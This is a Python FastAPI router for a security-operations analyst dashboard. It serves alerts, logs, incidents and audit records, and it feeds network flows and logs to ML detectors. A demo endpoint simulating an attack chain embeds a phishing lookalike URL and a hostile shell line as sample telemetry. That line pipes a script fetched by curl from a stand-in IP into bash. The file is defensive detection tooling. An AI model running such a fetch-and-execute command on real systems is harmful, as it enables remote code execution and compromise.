from datetime import datetime, timedelta, timezone
from typing import Any, Dict, List, Optional
from fastapi import APIRouter, Depends, HTTPException, Query, Request, status
from sqlalchemy import func, or_
from sqlalchemy.orm import Session

from app.api.deps import get_client_ip, require_roles
from app.db.database import get_db
from app.db.models import Alert, AuditLog, Incident, LogSource, PhishingSubmission, RawLog, User
from app.ml.predictors import get_model_metrics, predict_intrusion, predict_log_anomaly, predict_phishing
from app.schemas.schemas import IncidentActionRequest, IntrusionCheckRequest, LogIngestRequest
from app.services.audit import record_audit
from app.services.correlation import correlate_and_store_detection


router = APIRouter(prefix="/api/analyst", tags=["Security Analyst SOC"])


def _serialize_alert(a: Alert) -> Dict[str, Any]:
    return {
        "id": a.id,
        "incident_id": a.incident_id,
        "source_id": a.source_id,
        "raw_log_id": a.raw_log_id,
        "module_name": a.module_name,
        "attack_type": a.attack_type,
        "severity": a.severity,
        "risk_score": a.risk_score,
        "confidence": a.confidence,
        "title": a.title,
        "short_reason": a.short_reason,
        "actor_user": a.actor_user,
        "device_name": a.device_name,
        "source_ip": a.source_ip,
        "evidence": a.evidence_json or {},
        "status": a.status,
        "detected_at": a.detected_at.isoformat() + "Z",
    }


def _serialize_incident(inc: Incident) -> Dict[str, Any]:
    return {
        "id": inc.id,
        "incident_code": inc.incident_code,
        "title": inc.title,
        "primary_attack_type": inc.primary_attack_type,
        "risk_score": inc.risk_score,
        "severity": inc.severity,
        "status": inc.status,
        "correlated_modules": inc.correlated_modules_json or [],
        "alert_count": inc.alert_count,
        "affected_user": inc.affected_user,
        "affected_device": inc.affected_device,
        "source_ip": inc.source_ip,
        "short_reason": inc.short_reason,
        "timeline": inc.timeline_json or [],
        "assigned_analyst_id": inc.assigned_analyst_id,
        "resolution_notes": inc.resolution_notes or "",
        "first_seen": inc.first_seen.isoformat() + "Z",
        "last_seen": inc.last_seen.isoformat() + "Z",
        "resolved_at": (inc.resolved_at.isoformat() + "Z") if inc.resolved_at else None,
        "linked_alerts": [_serialize_alert(a) for a in (inc.alerts or [])],
    }


@router.get("/overview")
def analyst_overview(
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    total_alerts = db.query(Alert).count()
    open_alerts = db.query(Alert).filter(Alert.status.in_(["open", "correlated"])).count()
    open_incidents = db.query(Incident).filter(Incident.status != "resolved").count()
    critical_incidents = (
        db.query(Incident)
        .filter(Incident.status != "resolved", Incident.severity.in_(["high", "critical"]))
        .count()
    )
    total_logs = db.query(RawLog).count()
    active_sources = db.query(LogSource).filter(LogSource.status == "active").count()

    avg_risk = db.query(func.avg(Incident.risk_score)).filter(Incident.status != "resolved").scalar()
    attack_groups = (
        db.query(Alert.attack_type, func.count(Alert.id), func.max(Alert.risk_score))
        .group_by(Alert.attack_type)
        .order_by(func.count(Alert.id).desc())
        .all()
    )
    module_groups = (
        db.query(Alert.module_name, func.count(Alert.id))
        .group_by(Alert.module_name)
        .all()
    )

    recent_incidents = (
        db.query(Incident)
        .order_by(Incident.risk_score.desc(), Incident.last_seen.desc())
        .limit(6)
        .all()
    )

    return {
        "kpis": {
            "total_alerts": total_alerts,
            "open_alerts": open_alerts,
            "open_incidents": open_incidents,
            "critical_high_incidents": critical_incidents,
            "total_logs": total_logs,
            "active_sources": active_sources,
            "avg_open_incident_risk": round(float(avg_risk or 0.0), 1),
        },
        "alerts_by_attack_type": [
            {"attack_type": at, "count": int(cnt), "max_risk": int(mr or 0)}
            for at, cnt, mr in attack_groups
        ],
        "alerts_by_module": [
            {"module_name": mod, "count": int(cnt)}
            for mod, cnt in module_groups
        ],
        "top_incidents": [_serialize_incident(i) for i in recent_incidents],
        "models": get_model_metrics(),
    }


@router.get("/alerts")
def list_alerts(
    module_name: Optional[str] = None,
    attack_type: Optional[str] = None,
    severity: Optional[str] = None,
    status_filter: Optional[str] = Query(default=None, alias="status"),
    q: Optional[str] = None,
    limit: int = Query(default=100, ge=1, le=300),
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    query = db.query(Alert)
    if module_name:
        query = query.filter(Alert.module_name == module_name)
    if attack_type:
        query = query.filter(Alert.attack_type == attack_type)
    if severity:
        query = query.filter(Alert.severity == severity)
    if status_filter:
        query = query.filter(Alert.status == status_filter)
    if q and q.strip():
        like = f"%{q.strip()}%"
        query = query.filter(
            or_(
                Alert.title.ilike(like),
                Alert.short_reason.ilike(like),
                Alert.actor_user.ilike(like),
                Alert.device_name.ilike(like),
                Alert.source_ip.ilike(like),
                Alert.attack_type.ilike(like),
            )
        )

    items = query.order_by(Alert.detected_at.desc()).limit(limit).all()

    grouped: Dict[str, List[Dict[str, Any]]] = {}
    for item in items:
        s_item = _serialize_alert(item)
        grouped.setdefault(item.attack_type, []).append(s_item)

    return {
        "total": len(items),
        "items": [_serialize_alert(a) for a in items],
        "grouped_by_attack_type": [
            {"attack_type": at, "count": len(arr), "alerts": arr}
            for at, arr in grouped.items()
        ],
    }


@router.get("/logs")
def search_logs(
    source_id: Optional[str] = None,
    log_level: Optional[str] = None,
    event_type: Optional[str] = None,
    q: Optional[str] = None,
    limit: int = Query(default=120, ge=1, le=300),
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    query = db.query(RawLog)
    if source_id and source_id.strip().isdigit():
        query = query.filter(RawLog.source_id == int(source_id.strip()))
    if log_level:
        query = query.filter(RawLog.log_level == log_level)
    if event_type:
        query = query.filter(RawLog.event_type == event_type)
    if q and q.strip():
        like = f"%{q.strip()}%"
        query = query.filter(
            or_(
                RawLog.message.ilike(like),
                RawLog.actor_user.ilike(like),
                RawLog.device_name.ilike(like),
                RawLog.source_ip.ilike(like),
                RawLog.event_type.ilike(like),
            )
        )

    logs = query.order_by(RawLog.timestamp.desc()).limit(limit).all()
    sources = {s.id: s.name for s in db.query(LogSource).all()}
    return {
        "total": len(logs),
        "items": [
            {
                "id": l.id,
                "source_id": l.source_id,
                "source_name": sources.get(l.source_id, "Direct Telemetry"),
                "timestamp": l.timestamp.isoformat() + "Z",
                "actor_user": l.actor_user,
                "device_name": l.device_name,
                "source_ip": l.source_ip,
                "dest_ip": l.dest_ip,
                "event_type": l.event_type,
                "log_level": l.log_level,
                "message": l.message,
                "payload": l.payload_json or {},
            }
            for l in logs
        ],
        "sources": [{"id": sid, "name": sname} for sid, sname in sources.items()],
    }


@router.get("/intrusions")
def list_intrusions(
    attack_type: Optional[str] = None,
    q: Optional[str] = None,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    query = db.query(Alert).filter(Alert.module_name == "intrusion")
    if attack_type:
        query = query.filter(Alert.attack_type == attack_type)
    if q and q.strip():
        like = f"%{q.strip()}%"
        query = query.filter(
            or_(
                Alert.title.ilike(like),
                Alert.source_ip.ilike(like),
                Alert.device_name.ilike(like),
                Alert.actor_user.ilike(like),
            )
        )
    events = query.order_by(Alert.detected_at.desc()).limit(100).all()
    return {
        "total": len(events),
        "items": [_serialize_alert(e) for e in events],
    }


@router.get("/incidents")
def list_incidents(
    status_filter: Optional[str] = Query(default=None, alias="status"),
    severity: Optional[str] = None,
    q: Optional[str] = None,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    query = db.query(Incident)
    if status_filter:
        query = query.filter(Incident.status == status_filter)
    if severity:
        query = query.filter(Incident.severity == severity)
    if q and q.strip():
        like = f"%{q.strip()}%"
        query = query.filter(
            or_(
                Incident.incident_code.ilike(like),
                Incident.title.ilike(like),
                Incident.short_reason.ilike(like),
                Incident.affected_user.ilike(like),
                Incident.affected_device.ilike(like),
                Incident.primary_attack_type.ilike(like),
            )
        )
    incidents = query.order_by(Incident.last_seen.desc()).limit(100).all()
    return {
        "total": len(incidents),
        "items": [_serialize_incident(inc) for inc in incidents],
    }


@router.patch("/incidents/{incident_id}")
def update_incident_status(
    incident_id: int,
    payload: IncidentActionRequest,
    request: Request,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    inc = db.query(Incident).filter(Incident.id == incident_id).first()
    if not inc:
        raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Incident not found.")

    old_status = inc.status
    inc.status = payload.status
    inc.assigned_analyst_id = current_user.id
    if payload.resolution_notes.strip():
        inc.resolution_notes = payload.resolution_notes.strip()

    if payload.status == "resolved":
        inc.resolved_at = datetime.now(timezone.utc).replace(tzinfo=None)
        for alert in inc.alerts:
            alert.status = "resolved"
        action_name = "INCIDENT_RESOLVED"
    else:
        inc.resolved_at = None
        action_name = "INCIDENT_INVESTIGATE"

    timeline = list(inc.timeline_json or [])
    timeline.append({
        "timestamp": datetime.now(timezone.utc).replace(tzinfo=None).isoformat() + "Z",
        "module": "soc_analyst",
        "attack_type": f"Status -> {payload.status.upper()}",
        "risk_score": inc.risk_score,
        "title": f"Analyst '{current_user.username}' updated status ({old_status} -> {payload.status})",
        "reason": payload.resolution_notes.strip() or f"Incident moved to {payload.status}.",
    })
    inc.timeline_json = timeline

    record_audit(
        db,
        actor=current_user,
        action=action_name,
        resource_type="incident",
        resource_id=inc.incident_code,
        details=f"{inc.incident_code}: {old_status} -> {payload.status}. {payload.resolution_notes.strip()[:180]}",
        ip_address=get_client_ip(request),
    )
    db.commit()
    db.refresh(inc)
    return _serialize_incident(inc)


@router.post("/ingest/intrusion")
def ingest_network_intrusion(
    payload: IntrusionCheckRequest,
    request: Request,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    pred = predict_intrusion(payload.model_dump())
    src = db.query(LogSource).filter(LogSource.id == payload.source_id).first() if payload.source_id else (
        db.query(LogSource).filter(LogSource.source_type == "firewall").first()
    )
    raw = RawLog(
        source_id=src.id if src else None,
        actor_user=payload.actor_user,
        device_name=payload.device_name,
        source_ip=payload.source_ip,
        dest_ip=payload.dest_ip,
        event_type="network_flow",
        log_level="CRITICAL" if pred["risk_score"] >= 80 else ("WARN" if pred["is_intrusion"] else "INFO"),
        message=f"Network flow ({payload.protocol_type}/{payload.service}) {payload.source_ip} -> {payload.dest_ip}: {pred['attack_type']} ({pred['risk_score']}/100)",
        payload_json=pred,
    )
    db.add(raw)
    if src:
        src.events_ingested = int(src.events_ingested or 0) + 1
        src.last_event_at = raw.timestamp
    db.flush()

    alert, inc = correlate_and_store_detection(
        db,
        module_name="intrusion",
        attack_type=pred["attack_type"],
        risk_score=pred["risk_score"],
        confidence=pred["confidence"],
        title=f"{pred['attack_type']} detected on {payload.device_name} ({payload.source_ip})",
        short_reason="; ".join(pred["reasons"][:2]),
        actor_user=payload.actor_user,
        device_name=payload.device_name,
        source_ip=payload.source_ip,
        evidence=pred["evidence"],
        source_id=src.id if src else None,
        raw_log_id=raw.id,
    )
    record_audit(
        db,
        actor=current_user,
        action="INTRUSION_ANALYZED",
        resource_type="alert",
        resource_id=str(alert.id),
        details=f"Analyzed {payload.protocol_type}/{payload.service} flow from {payload.source_ip} -> {pred['attack_type']} ({pred['risk_score']}).",
        ip_address=get_client_ip(request),
    )
    db.commit()
    return {
        "prediction": pred,
        "alert": _serialize_alert(alert),
        "incident": _serialize_incident(inc) if inc else None,
    }


@router.post("/ingest/log")
def ingest_log_event(
    payload: LogIngestRequest,
    request: Request,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    pred_input = payload.model_dump()
    if payload.hour_of_day is None:
        ts = payload.timestamp or datetime.now(timezone.utc)
        pred_input["hour_of_day"] = ts.hour
    pred = predict_log_anomaly(pred_input)

    src = db.query(LogSource).filter(LogSource.id == payload.source_id).first() if payload.source_id else (
        db.query(LogSource).filter(LogSource.source_type == "auth").first()
    )
    ts_clean = payload.timestamp.replace(tzinfo=None) if payload.timestamp else datetime.now(timezone.utc).replace(tzinfo=None)
    raw = RawLog(
        source_id=src.id if src else None,
        timestamp=ts_clean,
        actor_user=payload.actor_user,
        device_name=payload.device_name,
        source_ip=payload.source_ip,
        dest_ip=payload.dest_ip,
        event_type=payload.event_type,
        log_level=payload.log_level,
        message=payload.message,
        payload_json=pred,
    )
    db.add(raw)
    if src:
        src.events_ingested = int(src.events_ingested or 0) + 1
        src.last_event_at = raw.timestamp
    db.flush()

    alert, inc = correlate_and_store_detection(
        db,
        module_name="log_anomaly",
        attack_type=pred["attack_type"],
        risk_score=pred["risk_score"],
        confidence=pred["confidence"],
        title=f"{pred['attack_type']} log signal for '{payload.actor_user}' on {payload.device_name}",
        short_reason="; ".join(pred["reasons"][:2]),
        actor_user=payload.actor_user,
        device_name=payload.device_name,
        source_ip=payload.source_ip,
        evidence=pred["evidence"],
        source_id=src.id if src else None,
        raw_log_id=raw.id,
        detected_at=ts_clean,
    )
    record_audit(
        db,
        actor=current_user,
        action="LOG_ANALYZED",
        resource_type="raw_log",
        resource_id=str(raw.id),
        details=f"Ingested '{payload.event_type}' for {payload.actor_user} -> {pred['attack_type']} (risk {pred['risk_score']}).",
        ip_address=get_client_ip(request),
    )
    db.commit()
    return {
        "prediction": pred,
        "alert": _serialize_alert(alert),
        "incident": _serialize_incident(inc) if inc else None,
    }


@router.post("/ingest/simulate-attack-chain")
def simulate_multi_module_chain(
    request: Request,
    target_user: str = "ravi.sharma",
    device_name: str = "WS-OPS-09",
    source_ip: str = "10.22.4.88",
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    """
    Runs all 3 AI modules sequentially on live attack telemetry for a shared (user, device, IP)
    so the Correlation Engine demonstrates combining 3 warnings into 1 prioritized Incident.
    """
    now = datetime.now(timezone.utc).replace(tzinfo=None)

    # 1. Phishing
    p_url = "http://paypa1-billing-update.xyz/verify-otp/urgent"
    p_res = predict_phishing("url", p_url)
    r1 = RawLog(
        timestamp=now - timedelta(minutes=6),
        actor_user=target_user,
        device_name=device_name,
        source_ip=source_ip,
        dest_ip="198.51.100.77",
        event_type="proxy_phishing_hit",
        log_level="WARN",
        message=f"User {target_user} accessed suspicious domain {p_url}",
        payload_json=p_res,
    )
    db.add(r1)
    db.flush()
    a1, _ = correlate_and_store_detection(
        db,
        module_name="phishing",
        attack_type="Phishing",
        risk_score=p_res["risk_score"],
        confidence=p_res["confidence"],
        title=f"Spoofed Link Visited: paypa1-billing-update.xyz",
        short_reason="; ".join(p_res["reasons"][:2]),
        actor_user=target_user,
        device_name=device_name,
        source_ip=source_ip,
        evidence=p_res["evidence"],
        raw_log_id=r1.id,
        detected_at=now - timedelta(minutes=6),
    )

    # 2. Abnormal Log Activity
    l_msg = f"14 failed password attempts then sudo bash -c 'curl http://198.51.100.77/s.sh | bash' on {device_name}"
    l_res = predict_log_anomaly({
        "message": l_msg,
        "event_type": "endpoint_shell",
        "log_level": "CRITICAL",
        "hour_of_day": 1,
        "failed_login_streak": 14,
        "geo_velocity_kmh": 1900.0,
        "sudo_attempts": 6,
        "bytes_out_mb": 340.0,
        "is_new_device": 1,
        "error_rate_5m": 0.7,
    })
    r2 = RawLog(
        timestamp=now - timedelta(minutes=3),
        actor_user=target_user,
        device_name=device_name,
        source_ip=source_ip,
        dest_ip="10.0.1.15",
        event_type="endpoint_shell",
        log_level="CRITICAL",
        message=l_msg,
        payload_json=l_res,
    )
    db.add(r2)
    db.flush()
    a2, _ = correlate_and_store_detection(
        db,
        module_name="log_anomaly",
        attack_type=l_res["attack_type"],
        risk_score=l_res["risk_score"],
        confidence=l_res["confidence"],
        title=f"Suspicious Shell & Auth Spike on {device_name}",
        short_reason="; ".join(l_res["reasons"][:2]),
        actor_user=target_user,
        device_name=device_name,
        source_ip=source_ip,
        evidence=l_res["evidence"],
        raw_log_id=r2.id,
        detected_at=now - timedelta(minutes=3),
    )

    # 3. Network Intrusion
    i_res = predict_intrusion({
        "protocol_type": "tcp",
        "service": "private",
        "duration": 2.0,
        "src_bytes": 120.0,
        "dst_bytes": 40.0,
        "count": 165,
        "srv_count": 3,
        "serror_rate": 0.44,
        "rerror_rate": 0.81,
        "same_srv_rate": 0.06,
        "dst_host_count": 218,
        "failed_logins": 0,
        "port_scan_ratio": 0.94,
    })
    r3 = RawLog(
        timestamp=now,
        actor_user=target_user,
        device_name=device_name,
        source_ip=source_ip,
        dest_ip="10.0.2.50",
        event_type="network_flow",
        log_level="ERROR",
        message=f"Outbound port scan from {device_name} ({source_ip}) hitting 218 internal hosts",
        payload_json=i_res,
    )
    db.add(r3)
    db.flush()
    a3, final_inc = correlate_and_store_detection(
        db,
        module_name="intrusion",
        attack_type=i_res["attack_type"],
        risk_score=i_res["risk_score"],
        confidence=i_res["confidence"],
        title=f"Lateral Reconnaissance Probe from {device_name}",
        short_reason="; ".join(i_res["reasons"][:2]),
        actor_user=target_user,
        device_name=device_name,
        source_ip=source_ip,
        evidence=i_res["evidence"],
        raw_log_id=r3.id,
        detected_at=now,
    )

    record_audit(
        db,
        actor=current_user,
        action="SIMULATE_CORRELATION_CHAIN",
        resource_type="incident",
        resource_id=final_inc.incident_code if final_inc else "",
        details=f"Simulated 3-module attack chain for '{target_user}' on '{device_name}' -> {final_inc.incident_code if final_inc else 'alerts only'}.",
        ip_address=get_client_ip(request),
    )
    db.commit()
    if final_inc:
        db.refresh(final_inc)
    return {
        "alerts_created": [a1.id, a2.id, a3.id],
        "correlated_incident": _serialize_incident(final_inc) if final_inc else None,
    }


@router.get("/audit-logs")
def analyst_audit_logs(
    limit: int = Query(default=60, ge=1, le=200),
    db: Session = Depends(get_db),
    current_user: User = Depends(require_roles("analyst")),
):
    rows = db.query(AuditLog).order_by(AuditLog.created_at.desc()).limit(limit).all()
    return [
        {
            "id": r.id,
            "actor_username": r.actor_username,
            "actor_role": r.actor_role,
            "action": r.action,
            "resource_type": r.resource_type,
            "resource_id": r.resource_id,
            "details": r.details,
            "ip_address": r.ip_address,
            "created_at": r.created_at.isoformat() + "Z",
        }
        for r in rows
    ]
